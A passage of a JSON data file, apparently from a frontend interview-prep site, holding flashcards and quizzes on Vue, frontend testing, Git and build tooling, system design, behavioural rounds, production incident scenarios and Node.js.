leaves first","<code>mode=\"out-in\"</code>"],["Class for moving list items","<code>name-move</code>"],["Animate on the first render too","<code>appear</code>"]],"vue":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"vu-query","h":"Server data: caching, races and optimistic updates","cards":[["Refetch everything under a key","<code>invalidateQueries({ queryKey })</code>"],["Time before data counts as old","<code>staleTime</code>"],["Keep the old page while loading the next","<code>placeholderData: keepPreviousData</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-render","h":"Render functions, JSX and generic components","cards":[["Arguments of h","Type, props, children"],["Type parameter on script setup","<code>generic=\"T\"</code>"],["A click listener in h","<code>onClick</code> in the props object"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-security","h":"Security in Vue apps","cards":[["Library to clean HTML","DOMPurify"],["Skip compiling a part of the page","<code>v-pre</code>"],["Prefix that makes a variable public in Vite","<code>VITE_</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-arch","h":"Structuring a large Vue app","cards":[["Public entry of a feature","Its <code>index.ts</code>"],["Behaviour without styling","Headless components, such as Reka UI"],["Component names should have…","At least two words, so they never clash with HTML"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"vu-output","h":"Predict the output: Vue reactivity","cards":[["Runs first, watch or DOM update?","The watcher, unless <code>flush: 'post'</code>"],["reactive(raw) called twice gives…","The same proxy"],["watchEffect first runs…","Immediately, during setup"]],"vue":1,"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"vu-machine","h":"Machine coding: an autocomplete","cards":[["Wait until typing stops","Debounce"],["Active option without moving focus","<code>aria-activedescendant</code>"],["Cancels the timer and the request","One <code>onWatcherCleanup</code>"]],"vue":1,"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"const { count } = reactive({ count: 0 }) is shown in a template and never updates. Why?","o":["reactive is async","count is a copied number","Templates can't read numbers","It needs nextTick"],"a":1,"e":"Use toRefs or a ref."},{"q":"Which tool derives a value and caches it?","o":["watch","watchEffect","computed","a method"],"a":2,"e":"It recalculates only when a dependency changes."},{"q":"How do you watch props.id?","o":["watch(props.id, fn)","watch(() => props.id, fn)","watch('id', fn)","watchEffect(props.id)"],"a":1,"e":"A getter is a source, and a plain value isn't."},{"q":"A child should support v-model with one line. Use…","o":["defineExpose","defineModel","defineSlots","provide"],"a":1,"e":"It creates the prop and the event."},{"q":"In Vue 3, v-if and v-for on the same element means…","o":["v-for runs first","v-if runs first and can't see the loop variable","A compile error","Both are ignored"],"a":1,"e":"Filter the list in a computed instead."},{"q":"Going from /users/1 to /users/2 shows the old user. Why?","o":["The browser cached it","The component was reused and setup didn't run again","Guards blocked it","props: true was missing"],"a":1,"e":"Watch the param."},{"q":"How do you destructure state from a Pinia store safely?","o":["toValue(store)","{ ...store }","storeToRefs(store)","JSON.parse"],"a":2,"e":"It returns refs that stay connected."},{"q":"Data loaded with $fetch in a Nuxt page's setup is requested…","o":["once on the server","once in the browser","on the server and again in the browser","only after a click"],"a":2,"e":"useFetch passes the server's result along."},{"q":"Which hook runs only in the browser with the DOM ready?","o":["setup","onMounted","onServerPrefetch","beforeCreate"],"a":1,"e":"Mount hooks don't run during SSR."},{"q":"A dialog is cut off by a parent's overflow: hidden. Use…","o":["KeepAlive","Suspense","Teleport","v-show"],"a":2,"e":"It renders the DOM elsewhere, such as in the body."},{"q":"A list component should let its parent design each row. Use…","o":["v-html","an event","a scoped slot","provide"],"a":2,"e":"The child passes the row to the parent's markup."},{"q":"Vite built the app, but a wrong prop type was missed. What finds it?","o":["Vitest","vue-tsc","Prettier","Pinia"],"a":1,"e":"Vite removes types without checking them."},{"q":"A watcher on n, and n.value++ runs twice in one function. The callback runs…","o":["twice","once, with the last value","never","before the next line"],"a":1,"e":"Changes are batched."},{"q":"Which of these does Vue NOT make safe?","o":["{{ text }}",":title=\"text\"",":href=\"url\"",":alt=\"text\""],"a":2,"e":"The protocol isn't checked, so javascript: links work."},{"q":"A user leaves a page open during a release and clicks a lazy route. The import fails because…","o":["the token expired","the old chunk was removed","Pinia was reset","the route has no name"],"a":1,"e":"File names changed with the new build."},{"q":"What should an optimistic update always have?","o":["A spinner","A second request first","A way to restore the old data","A watcher"],"a":2,"e":"The request can fail."},{"q":"A custom directive adds a document listener in mounted. Where do you remove it?","o":["updated","beforeUnmount","created","It's automatic"],"a":1,"e":"Vue doesn't know about listeners you add yourself."},{"q":"Which list animation needs a stable key to look right?","o":["v-show","Transition with mode","Moves in a TransitionGroup","Suspense"],"a":2,"e":"Vue matches old and new positions by key."}],"id":"vue","title":"Vue","meta":"Reactivity, Composition API, Pinia, Nuxt","lead":"Vue 3 from templates to production: how reactivity works, computed and watchers, components and slots, composables, Vue Router, Pinia, Nuxt and server rendering, testing, moving on from Vue 2, output questions and machine coding."},{"n":13,"secs":[{"k":"","id":"te-strategy","h":"What to test, and at which level","cards":[["Base of the testing trophy","Static analysis: types and linting"],["Where most frontend bugs live","Between units, so integration tests pay off"],["Two marks of a good test","Fails when behaviour breaks, survives refactoring"],["Coverage is good for…","Finding untested areas, not proving quality"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-unit","h":"Unit tests with Vitest and Jest","cards":[["Deep equality that notices undefined keys","<code>toStrictEqual</code>"],["Table-driven tests","<code>it.each([...])</code>"],["Testing that a function throws","<code>expect(() =&gt; fn()).toThrow()</code>"],["Three parts of a test","Arrange, act, assert"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"te-doubles","h":"Mocks, stubs, spies and fake timers","cards":[["Spy","Records how something was called"],["Fake","A simplified working implementation"],["Advance timers with promises","<code>advanceTimersByTimeAsync</code>"],["Where to mock","At the edges of your system"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"te-network","h":"Testing async code and the network with MSW","cards":[["Override one handler in a test","<code>server.use(…)</code>"],["Wait for an element to appear","<code>await screen.findBy…</code>"],["Simulate a network failure in MSW","<code>HttpResponse.error()</code>"],["TanStack Query in tests","New QueryClient per test, <code>retry: false</code>"]],"viz":"mswflow","iq":[0,0,0,0,0,0]},{"k":"","id":"te-component","h":"Component tests that survive refactoring","cards":[["First-choice query","<code>getByRole</code> with a name"],["Checking absence","<code>queryBy…</code> with <code>not.toBeInTheDocument()</code>"],["jsdom's biggest limitation","No layout"],["Realistic typing and clicking","<code>@testing-library/user-event</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-e2e","h":"End-to-end tests with Playwright","cards":[["Why locators don't go stale","They're resolved again for each action"],["Save login state","<code>context.storageState({ path })</code>"],["Main cause of flaky E2E tests","Fixed waits and shared data"],["Best tool for a CI-only failure","The Playwright trace"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-visual","h":"Visual regression and accessibility testing","cards":[["Playwright screenshot assertion","<code>toHaveScreenshot()</code>"],["Best place to generate baselines","The same container image as CI"],["Scan again with axe after…","Opening menus and dialogs"],["Manual accessibility minimum","Keyboard only, screen reader, zoom, reduced motion"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"te-practice","h":"Test suites in practice: flakiness, TDD and contracts","cards":[["Red, green, refactor","The TDD cycle"],["Consumer-driven contracts","The frontend records what it needs and the backend verifies it"],["First step with a flaky suite","Measure, then quarantine with an owner"],["Tests your tests","Mutation testing (Stryker)"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which failure is an end-to-end test best at finding?","o":["A rounding error","The login page can't reach the real API","A typo in a type","A missing key"],"a":1,"e":"Only E2E runs the deployed parts together."},{"q":"Which query should you try first in Testing Library?","o":["getByTestId","querySelector","getByRole","getByText"],"a":2,"e":"It matches how users and assistive technology find elements."},{"q":"getByText throws, but the text appears after a fetch. Use…","o":["queryByText","findByText","a longer timeout in getBy","setTimeout"],"a":1,"e":"findBy waits for the element."},{"q":"Best way to test a 5-second polling interval?","o":["Wait 5 seconds","Change the code to 5 ms","Fake timers","Skip it"],"a":2,"e":"Advance the clock instantly and deterministically."},{"q":"A test passes alone but fails in the full suite. The likely cause?","o":["Slow CPU","State shared between tests","A wrong matcher","Too many assertions"],"a":1,"e":"Something leaks from another test."},{"q":"Why build visual baselines in CI's container?","o":["It's cheaper","Fonts and rendering differ between systems","Git needs it","To skip reviews"],"a":1,"e":"The same environment gives the same pixels."},{"q":"What's wrong with waitForTimeout(2000)?","o":["It's deprecated in CSS","It's either too short or too long","It only works in Chrome","Nothing"],"a":1,"e":"Wait for a condition instead."},{"q":"You fix a production bug. What should come with it?","o":["A snapshot","A test that failed before the fix","Higher coverage targets","A retry"],"a":1,"e":"It proves the fix and stops the bug coming back."},{"q":"Which double is an in-memory database?","o":["Spy","Stub","Fake","Dummy"],"a":2,"e":"It's a working, simplified version."},{"q":"axe reports no violations. The page is…","o":["Fully accessible","Free of detectable rule violations only","Ready for certification","Inaccessible"],"a":1,"e":"Manual checks are still needed."}],"id":"testing","title":"Frontend Testing","meta":"Strategy, Vitest, MSW, Playwright, a11y","lead":"How to test frontend code with confidence: choosing what to test, unit and component tests, mocking, the network, end-to-end tests, visual and accessibility checks, and keeping a suite fast and trusted.","qnote":"<p>These questions cover testing JavaScript and frontend code. For Vitest setup and Vitest vs Jest, see <a href=\"../te-unit/\">Unit tests with Vitest and Jest</a>. Testing Python code? See <a href=\"../py-testing/\">pytest interview questions</a>.</p>"},{"n":14,"secs":[{"k":"","id":"to-git","h":"How Git works: commits, branches, merge and rebase","cards":[["A Git branch is…","A movable pointer to a commit"],["Safe force push","<code>git push --force-with-lease</code>"],["Stage only parts of a file","<code>git add -p</code>"],["Golden rule of rebasing","Don't rebase commits other people have built on"]],"viz":"gitgraph","iq":[0,0,0,0,0,0]},{"k":"","id":"to-gitteam","h":"Git in a team: undoing, conflicts and reviews","cards":[["Undo the last local commit but keep the changes","<code>git reset --soft HEAD~1</code>"],["Binary search for a bad commit","<code>git bisect</code>"],["Record of where HEAD has been","<code>git reflog</code>"],["Trunk-based development needs…","Strong CI and feature flags"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"to-npm","h":"npm, versions and lockfiles","cards":[["Install exactly what's in the lockfile","<code>npm ci</code>"],["Why is this package installed?","<code>npm explain &lt;name&gt;</code>"],["Phantom dependency","One you import without declaring it"],["Peer dependency","The host app must provide it"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-bundlers","h":"How bundlers work","cards":[["Stages of a bundler","Resolve, transform, build graph, tree-shake, split, minify"],["Vite 8's bundler","Rolldown, written in Rust"],["File name with a hash","Enables long-term caching"],["webpack loader vs plugin","Transforms one file type, or hooks into the whole build"]],"viz":"bundler","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-transpile","h":"Transpiling, polyfills and source maps","cards":[["Optional chaining in an old browser","Transpile it"],["Promise.any in an old browser","Polyfill it"],["Three steps of a transpiler","Parse, transform, generate"],["Baseline widely available","30 months after it works in all major engines"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"to-lint","h":"Linting, formatting and Git hooks","cards":[["Turn off ESLint rules that clash with Prettier","<code>eslint-config-prettier</code>"],["Run tools on staged files only","<code>lint-staged</code>"],["ESLint's current config file","<code>eslint.config.js</code> (flat config)"],["Keep git blame useful after reformatting","<code>.git-blame-ignore-revs</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"to-cicd","h":"CI/CD pipelines for frontend","cards":[["Build once, promote everywhere","Release exactly the files you tested"],["Chunk load errors after a release","Old chunks were deleted while tabs were still open"],["Continuous delivery vs deployment","Manual release button, or automatic release"],["Safest way for CI to log in to a cloud","Short-lived OIDC credentials"]],"viz":"pipeline","iq":[0,0,0,0,0,0]},{"k":"","id":"to-release","h":"Releases, feature flags and production monitoring","cards":[["Canary release","A small share of traffic gets the new version first"],["Send data while the page closes","<code>navigator.sendBeacon</code>"],["Percentile to use for web vitals","The 75th"],["Every feature flag needs…","An owner and a removal date"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does git rebase do to your commits?","o":["Deletes them","Merges them into one","Recreates them on a new base","Moves them without changing ids"],"a":2,"e":"New parents mean new commit ids."},{"q":"Safest way to undo a commit that others have pulled?","o":["reset --hard","revert","amend","push --force"],"a":1,"e":"Revert adds a new commit."},{"q":"Which command fails if package.json and the lockfile disagree?","o":["npm install","npm ci","npm update","npm audit"],"a":1,"e":"It installs exactly what's in the lockfile."},{"q":"A UI library should list React under…","o":["dependencies","devDependencies","peerDependencies","bundledDependencies"],"a":2,"e":"The app then provides a single copy."},{"q":"Tree shaking relies on…","o":["CommonJS","Static ES module imports","Source maps","Minification"],"a":1,"e":"Static structure shows what's unused."},{"q":"Optional chaining fails in an old browser. You need to…","o":["Polyfill it","Transpile it","Add a source map","Use a CDN"],"a":1,"e":"It's syntax, not a missing function."},{"q":"Who enforces lint rules for certain?","o":["The editor","Pre-commit hooks","Required CI checks","Prettier"],"a":2,"e":"The others can be skipped."},{"q":"After each release some users see \"Failed to fetch dynamically imported module\". Fix?","o":["Disable code splitting","Keep old chunks available for a while","Cache index.html longer","Remove hashes"],"a":1,"e":"Open tabs still ask for the previous files."},{"q":"Which variable is safe to expose in a frontend bundle?","o":["A database password","A payment secret key","A publishable key restricted by domain","A signing secret"],"a":2,"e":"Anything in the bundle is public."},{"q":"Errors jump just after a 5% canary. First step?","o":["Continue to 50%","Send traffic back to the old version","Add more logging","Wait a day"],"a":1,"e":"Limit the damage, then investigate."}],"id":"tooling","title":"Tooling and Workflow","meta":"Git, npm, bundlers, linting, CI/CD","lead":"The tools around the code: how Git really works, dependencies and lockfiles, bundlers, transpiling and polyfills, linting, CI/CD pipelines, releases and production monitoring."},{"id":"sysdesign","n":15,"title":"Frontend System Design","meta":"RADIO, architecture, APIs, case studies","lead":"How to answer frontend system design rounds: the RADIO framework, requirements, client architecture, API and data design, performance at scale, four classic case studies, cross-cutting concerns and scaling teams.","secs":[{"k":"","id":"sd-intro","h":"The frontend system design interview","viz":"radio","cards":[["RADIO","Requirements, Architecture, Data model, Interface, Optimisations"],["Component vs product questions","Component: API, a11y, states. Product: architecture, data flow, rendering."],["First thing to do","Clarify requirements and state assumptions."],["What gets graded","Structure, trade-offs, frontend depth, communication."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-req","h":"Requirements, scope and estimation","cards":[["Three requirement lists","Functional, non-functional, out of scope."],["Key frontend non-functionals","Performance, a11y, i18n, offline, SEO, security."],["Typeahead request-rate fix","Debounce plus cache."],["DOM size rule of thumb","Thousands of nodes per list: virtualise."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-arch","h":"Client architecture","viz":"clientarch","cards":[["Five kinds of client state","Server cache, URL, local UI, global client, form."],["Why an API client layer?","Auth, retries, errors, dedupe and typing in one place."],["Feature-based folders","Group components, hooks, API calls and tests by feature."],["SEO + mostly static page","SSG or ISR"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-api","h":"API design from the client’s side","cards":[["Cursor vs offset","Cursor: stable and fast for live lists. Offset: page numbers, unstable when data changes."],["When to use SSE","One-way server push: notifications, scores, AI streams."],["Purpose of idempotency keys","Make retries safe from duplicates."],["What is a BFF?","A frontend-owned API layer shaped for each client."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-state","h":"Data model, normalisation and sync","cards":[["Normalised store shape","Entities by id; lists hold ids."],["Optimistic update steps","Snapshot, apply, send, roll back on error, reconcile."],["Cross-tab sync tool","BroadcastChannel"],["Derived data rule","Compute during render; don’t store it."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-perf","h":"Performance at scale","cards":[["Good CWV thresholds","LCP ≤ 2.5s, INP ≤ 200ms, CLS ≤ 0.1 (p75)"],["10k-row list solution","Virtualisation plus pagination."],["Budget enforcement tools","size-limit, Lighthouse CI, RUM alerts"],["Lab vs field","Lab for debugging; field for truth."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-feed","h":"Case study: news feed with infinite scroll","cards":[["Feed pagination type","Cursor"],["New posts UX","A banner; prepend on click."],["Feed ARIA role","role=\"feed\" with article items"],["Image CLS prevention in feeds","Width and height from the API."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-auto","h":"Case study: autocomplete / typeahead","cards":[["Autocomplete pipeline","Debounce, cache, abort, fetch, render."],["Combobox key attribute","aria-activedescendant"],["Cache type for queries","LRU with optional TTL."],["IME handling","Wait for compositionend before querying."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-chat","h":"Case study: chat and messaging","cards":[["Prevent duplicate sends","Client-generated UUID as an idempotency key."],["Detect dead sockets","Heartbeat ping/pong with timeout."],["History pagination direction","Backwards with a cursor; preserve scroll."],["Mark as read when…","Messages are visible and the tab is focused."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-grid","h":"Case study: large data grid and dashboard","cards":[["Server-side row model","The grid fetches blocks of rows as you scroll."],["Grid a11y attributes","role=\"grid\", aria-rowcount, aria-rowindex, aria-sort"],["Live update strategy","Buffer and apply per frame, keyed by row id."],["Where to compute aggregates on big data","Server or a Web Worker."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-cross","h":"Cross-cutting concerns","cards":[["i18n message format","ICU (plural, select)"],["RTL CSS technique","Logical properties (margin-inline-start) plus dir=\"rtl\""],["Safe rollout tools","Feature flags, canaries, kill switches"],["Frontend observability basics","Error tracking, RUM vitals, logs, session replay."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sd-scale","h":"Scaling frontend teams: micro-frontends, monorepos, design systems","cards":[["Module Federation shares React as…","A singleton"],["Simplest micro-frontend split","By route, behind a proxy."],["Monorepo tools","Turborepo, Nx, pnpm workspaces"],["Design system layers","Tokens, primitives, patterns, docs, governance."]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does the O in RADIO stand for?","o":["Observability","Optimisations and deep dives","Offline","Ownership"],"a":1,"e":"Requirements, Architecture, Data model, Interface, Optimisations."},{"q":"Best pagination for a live chat history?","o":["Offset","Cursor","Page numbers","Random access"],"a":1,"e":"Cursor pagination is stable with inserts."},{"q":"Where should focus stay in an autocomplete while navigating options?","o":["On each option","In the input with aria-activedescendant","On the listbox","On the document"],"a":1,"e":"The combobox pattern keeps focus in the input."},{"q":"Messages should be ordered by…","o":["Client clock","Server sequence number","Arrival order in the socket only","Message id string"],"a":1,"e":"Server sequence is authoritative."},{"q":"Main reason to choose micro-frontends?","o":["Better performance","Independent deploys for many teams","Easier state sharing","SEO"],"a":1,"e":"They solve organisational scaling problems."},{"q":"New posts arrive while reading a feed. Best UX?","o":["Insert above immediately","Show a \"N new posts\" banner","Reload","Hide them"],"a":1,"e":"Avoid scroll jumps; let the user opt in."},{"q":"Filters on a dashboard should be stored in…","o":["Local state","The URL","A cookie","sessionStorage only"],"a":1,"e":"URL state is shareable and survives reloads."},{"q":"High-frequency grid updates should be…","o":["Applied per message","Batched per animation frame by row id","Ignored","Polled"],"a":1,"e":"Batching bounds render work."},{"q":"Which is a non-functional requirement?","o":["Users can like posts","LCP under 2.5s on mid-range Android","Users can comment","Posts show images"],"a":1,"e":"Performance targets are non-functional."},{"q":"Correct handling for plurals across languages?","o":["String concatenation","ICU plural messages","if n === 1","CSS content"],"a":1,"e":"ICU handles each language’s plural rules."}]},{"n":16,"secs":[{"k":"","id":"ir-complexity","h":"Big-O for frontend engineers","cards":[["Cost of <code>array.includes</code>","O(n)"],["Fix for <code>includes</code> inside a loop","Build a Set first"],["Cost of sorting","O(n log n)"],["Recursion's hidden cost","Stack space equal to its depth"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-patterns","h":"Coding patterns: hash map, two pointers, sliding window, stack","cards":[["Longest contiguous stretch","Sliding window"],["Matching brackets","Stack"],["Pair in a sorted array","Two pointers"],["First step after understanding the problem","State the brute force and its complexity"]],"viz":"slidingwindow","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-trees","h":"Trees and recursion: DOM, menus and nested data","cards":[["Flat list to tree in O(n)","Map by id, then push each node into its parent"],["BFS uses a…","Queue"],["Deep recursion fix","A loop with your own stack"],["children vs childNodes","Elements only, or all nodes including text"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-otp","h":"Machine coding: OTP input and star rating","cards":[["SMS code autofill","<code>autocomplete=\"one-time-code\"</code>"],["Number keypad without number input problems","<code>inputmode=\"numeric\"</code> on a text input"],["Star rating semantics","A radio group inside a fieldset"],["First edge case interviewers try on OTP","Pasting the whole code"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-explorer","h":"Machine coding: file explorer and nested comments","cards":[["Editable tree state","Nodes by id plus <code>childIds</code>"],["Collapse all needs…","Open state lifted into a Set of ids"],["Undo with immutable state","Past and future arrays"],["Very large trees","Flatten visible rows and virtualise"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-vanilla","h":"Machine coding without a framework","cards":[["Find the clicked button in a delegated listener","<code>e.target.closest('[data-action]')</code>"],["Insert user text safely","<code>textContent</code>"],["Built-in modal with focus handling","<code>dialog.showModal()</code>"],["Cost of replacing all children","Lost focus, scroll and typed text"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ir-behaviour","h":"Behavioural interviews with STAR","cards":[["STAR","Situation, Task, Action, Result"],["Length of an answer","About two minutes"],["Story bank","Six to eight true stories in bullet points"],["If you have no number","Describe the effect honestly. Don't invent one."]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"ir-lead","h":"Senior and lead rounds: project deep dives and leadership","cards":[["Structure of a decision story","Options, choice, reason, cost"],["ADR","A short record of context, options, decision and consequences"],["Pushing back on scope","Offer options with their cost"],["A question worth asking them","What does success look like after six months?"]],"iq":[0,0,0,0,0,0,0]}],"quiz":[{"q":"Complexity of looking up a value in a Map?","o":["O(1) on average","O(log n)","O(n)","O(n²)"],"a":0,"e":"It uses hashing."},{"q":"\"Longest substring without repeating characters\" uses…","o":["A stack","A sliding window","Binary search","Recursion"],"a":1,"e":"It's the longest contiguous stretch with a condition."},{"q":"Which pattern checks matching brackets?","o":["Queue","Two pointers","Stack","Hash map only"],"a":2,"e":"The most recent opening bracket must close first."},{"q":"Building a tree from rows with parentId in O(n) needs…","o":["Sorting","Nested loops","A Map from id to node","Recursion with filter"],"a":2,"e":"Index once, then link once."},{"q":"Why not use type=\"number\" for an OTP box?","o":["It isn't supported on phones","It drops leading zeros and accepts e","It blocks paste","It's slower"],"a":1,"e":"Use a text input with inputmode numeric."},{"q":"Best state shape for an explorer with rename and move?","o":["Nested arrays","Nodes by id with child ids","The DOM","A string path list"],"a":1,"e":"Each change touches only a few entries."},{"q":"What's the safest way to show user text in plain JavaScript?","o":["innerHTML","textContent","document.write","insertAdjacentHTML"],"a":1,"e":"It's never parsed as HTML."},{"q":"In a STAR answer, most of the time goes to…","o":["Situation","Task","Action","Result"],"a":2,"e":"They're assessing what you did."},{"q":"Asked about a failure, you should…","o":["Say you have none","Blame the process","Own a real one and say what changed","Change the subject"],"a":2,"e":"Ownership and learning are what count."},{"q":"\"Why did you choose that?\" is best answered with…","o":["It's popular","The alternatives, the reason and the cost","The documentation link","My manager chose"],"a":1,"e":"Trade-offs show judgement."}],"id":"rounds","title":"Coding and Behavioural Rounds","meta":"Algorithms, machine coding, STAR, lead rounds","lead":"The rest of the interview loop: Big-O, the coding patterns that come up most, trees and recursion, machine coding walkthroughs, behavioural answers with STAR, and senior and lead conversations."},{"n":17,"secs":[{"k":"","id":"sc-method","h":"How to answer \"what would you do if…\" questions","cards":[["Five steps for any scenario","Scope, protect, isolate, fix, prevent"],["Most useful debugging question","What changed?"],["End every scenario answer with","How you'd verify it and prevent it"],["If you don't know the cause","Say so, and explain how you'd narrow it down"]],"viz":"scenarioflow","iq":[0,0,0,0,0,0]},{"k":"","id":"sc-prod","h":"Production incidents: blank pages, broken releases and \"works on my machine\"","cards":[["Blank page after a release","Old tab, deleted chunk"],["Bottom button hidden on iPhone","<code>100vh</code>: use <code>100dvh</code>"],["iPhone zooms when you tap an input","Its text is smaller than 16px"],["Crash with \"removeChild\" for some users","Auto-translation or an extension changed the DOM"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-slow","h":"Performance complaints: slow pages, laggy typing and memory leaks","cards":[["Keep typing smooth with a heavy list","<code>useDeferredValue</code>, with a memoised list"],["Find a leak","Repeat the action and compare heap snapshots"],["Vitals changed without a release","Tags, CMS content, ads, tests, devices"],["Google's field data covers","28 days"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-data","h":"Data and API problems: double payments, stale data and expired tokens","cards":[["Safe retry of a payment","The same idempotency key"],["Five 401s at once","One shared refresh promise"],["Lost updates between two editors","Version or <code>ETag</code>, and a 409 or 412"],["<code>new Date('2026-03-05')</code> is midnight in","UTC"]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"sc-react","h":"React bugs from real projects","cards":[["Form keeps the last customer's values","Add <code>key={customer.id}</code>"],["Input loses focus on each letter","The component is being remounted"],["Wrong row keeps the state","<code>key={index}</code>"],["Endless requests from an effect","A dependency is new on every render"]],"react":1,"iq":[0,0,0,0,0,0,0,0],"play":1},{"k":"","id":"sc-next","h":"Next.js problems in production","cards":[["Share a value within one request only","React's <code>cache()</code>"],["Personal responses need","<code>Cache-Control: private, no-store</code>"],["First check after traffic drops from a migration","<code>noindex</code>, robots.txt and redirects"],["Too many database connections","A pooler, and one client per process"]],"iq":[0,0,0,0,0,0,0,0]},{"k":"","id":"sc-ui","h":"Layout, mobile and accessibility complaints","cards":[["Cut off vs covered","<code>overflow</code> vs stacking context"],["Avoid a white flash in dark mode","Set the theme in the <code>&lt;head&gt;</code> before the first paint"],["Stops layout jumps from images","<code>width</code> and <code>height</code> attributes"],["First accessibility test","Use the page with only the keyboard"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"sc-team","h":"Situations at work: deadlines, reviews, legacy code and conflict","cards":[["Bad news should come","Early, and with options"],["A review discussion after two rounds","Talk, then write down the result"],["Tests for old code that record what it does","Characterisation tests"],["When asked to skip safety checks","Explain the risk in business terms and offer a faster safe option"]],"iq":[0,0,0,0,0,0,0,0]},{"k":"","id":"sc-forms","h":"Form input scenarios: blocking paste and handling script input","cards":[["Event type for a paste in <code>beforeinput</code>","<code>insertFromPaste</code>"],["Standard that says password managers must be allowed","NIST SP 800-63B"],["Show user text safely without a framework","<code>textContent</code>"],["Field where escaping isn't enough","A URL: check the protocol"]],"iq":[0,0,0,0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Errors start five minutes after your release. You should first…","o":["Debug in production","Roll back","Add logs","Email all users"],"a":1,"e":"Protect users, then investigate."},{"q":"After a release, old tabs fail when they open a lazy page. Why?","o":["The CDN is down","They ask for a chunk file that no longer exists","React is outdated","Cookies expired"],"a":1,"e":"The file names changed with the new build."},{"q":"What guarantees that a payment isn't charged twice?","o":["Disabling the button","A loading spinner","An idempotency key checked by the server","A confirm dialog"],"a":2,"e":"Only the server can recognise repeats."},{"q":"Five requests receive 401 at the same moment. How many refresh calls should be made?","o":["Five","One","None","One per second"],"a":1,"e":"All of them wait for the same refresh."},{"q":"A profile form shows the previous customer's values. Simplest fix?","o":["Reload the page","useMemo","key={customer.id}","A global store"],"a":2,"e":"A new key resets the state."},{"q":"A birthday appears one day early in the USA. Why?","o":["Leap years","The date was read as midnight UTC","A wrong font","A slow API"],"a":1,"e":"Local time there is still the evening before."},{"q":"One user sees another user's account page. First action?","o":["Ask them to log out","Turn off the shared cache or roll back","Write a test","Improve the design"],"a":1,"e":"It's a privacy incident, so stop it first."},{"q":"A dashboard slows down during the day. What do you look for?","o":["A bigger server","Memory that grows, such as listeners without cleanup","More images","A new font"],"a":1,"e":"Compare heap snapshots."},{"q":"z-index: 99999 doesn't bring a menu to the front. Why?","o":["The number is too large","A parent created its own stacking context","z-index needs flex","It needs !important"],"a":1,"e":"It competes only inside that context."},{"q":"Search traffic fell after a migration. What do you check first?","o":["The colours","noindex, robots.txt and redirects","The React version","Social media"],"a":1,"e":"These remove pages from search completely."}],"id":"scenarios","title":"Real-World Scenarios","meta":"Incidents, slow pages, data bugs, work situations","lead":"Questions based on situations developers meet at work: a blank page after a release, a customer charged twice, a form with the wrong data, a deadline that doesn’t fit. Each one covers how to investigate, how to fix it and what to say in the interview."},{"n":18,"secs":[{"k":"","id":"nd-arch","h":"How Node.js works","cards":[["Default thread pool size","4, set with <code>UV_THREADPOOL_SIZE</code>"],["Runs JavaScript in Node","V8"],["Runs the event loop in Node","libuv"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-loop","h":"The event loop, nextTick and setImmediate","cards":[["Phase that runs setImmediate","Check"],["Queue that runs before promises (CommonJS)","<code>process.nextTick</code>"],["Measure blocking","<code>monitorEventLoopDelay()</code>"]],"viz":"ndloop","iq":[0,0,0,0,0,0]},{"k":"","id":"nd-modules","h":"Modules, npm and TypeScript","cards":[["<code>__dirname</code> in ES modules","<code>import.meta.dirname</code>"],["^1.4.2 allows up to…","Any 1.x version, not 2.0"],["Install exactly the lockfile","<code>npm ci</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"nd-async","h":"Async patterns, errors and EventEmitter","cards":[["Timeout for fetch","<code>AbortSignal.timeout(ms)</code>"],["Keep the original error","<code>new Error(msg, { cause })</code>"],["Event as a promise","<code>await once(emitter, 'name')</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"nd-streams","h":"Streams, buffers and backpressure","cards":[["Connect streams safely","<code>pipeline</code> from <code>node:stream/promises</code>"],["Event after a full buffer empties","<code>drain</code>"],["Stream that changes data","Transform"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"nd-scale","h":"Worker threads, cluster and child processes","cards":[["Worker pool library","<code>piscina</code>"],["Safe way to run a program with 